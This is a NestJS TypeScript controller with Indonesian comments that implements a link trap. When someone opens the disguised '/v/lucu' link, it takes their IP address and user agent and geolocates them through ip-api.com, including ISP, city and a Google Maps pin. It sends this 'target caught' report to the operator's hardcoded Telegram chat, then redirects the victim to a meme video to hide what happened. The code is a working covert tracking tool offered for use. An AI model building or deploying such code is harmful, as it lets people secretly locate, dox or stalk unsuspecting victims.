import { Controller, Get, Req, Res } from '@nestjs/common';
import { Request, Response } from 'express';
import { InjectBot } from 'nestjs-telegraf';
import { Telegraf } from 'telegraf';

@Controller('v')
export class TrapController {
  
  constructor(@InjectBot() private readonly bot: Telegraf) {}

  @Get('lucu')
  async catchTarget(@Req() req: any, @Res() res: any) {
    // 1. Ekstrak IP dan bersihkan formatnya
    let ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
    // Bersihin kalau target pakai IPv6 atau lewat proxy
    if (typeof ip === 'string' && ip.includes(',')) ip = ip.split(',')[0]; 
    if (typeof ip === 'string' && ip.startsWith('::ffff:')) ip = ip.replace('::ffff:', '');

    const userAgent = req.headers['user-agent'];
    const time = new Date().toLocaleString('id-ID');

    // 2. AUTO-OSINT: Tarik data Lokasi & ISP secara real-time pakai API ip-api
    let location = 'Sedang melacak...';
    let isp = 'Unknown ISP';
    let mapsLink = '-';

    try {
      // Server lu nembak API buat nanya info IP tersebut
      const response = await fetch(`http://ip-api.com/json/${ip}`);
      const geo = await response.json();

      if (geo.status === 'success') {
        location = `${geo.city}, ${geo.regionName}, ${geo.country}`;
        isp = geo.isp;
        // Bikin link Drop Pin Maps pakai titik kordinat target!
        mapsLink = `https://www.google.com/maps?q=${geo.lat},${geo.lon}`;
      } else {
        location = 'IP Lokal / Gagal Dilacak';
      }
    } catch (err) {
      console.log('⚠️ Gagal ekstrak data lokasi API');
    }

    // 3. Format Laporan Tingkat Dewa
    const message = `
🚨 **[ALARM] TARGET MASUK PERANGKAP!** 🚨
========================
🌐 **IP Target:** \`${ip}\`
🏢 **Provider/ISP:** ${isp}
📍 **Estimasi Lokasi:** ${location}

🗺️ **[ KLIK LIHAT LOKASI DI GOOGLE MAPS ](${mapsLink})**

📱 **Perangkat:** \`${userAgent}\`
🕒 **Waktu:** ${time}
========================
*Sistem deteksi lokasi otomatis aktif.*`;

    console.log(`\n🚨 KENA TRAP: ${ip} | ${isp} | ${location}\n`);

    try {
      // 4. MASUKIN ANGKA CHAT ID LU DI SINI ⚠️
      const chatID = '6299242545'; // <--- Jangan lupa ganti lagi pakai ID lu bro!
      
      // Kirim laporan ke HP lu (link_preview_options biar rapi ga muncul kotak di chat)
      await this.bot.telegram.sendMessage(chatID, message, { 
        parse_mode: 'Markdown',
        link_preview_options: { is_disabled: true } 
      });
    } catch (error: any) {
      console.log('⚠️ Gagal kirim ke Telegram. Error:', error.message);
    }

    // 5. Redirect ke video meme
    return res.redirect('https://www.youtube.com/shorts/3PjXWcIqXp0'); 
  }
}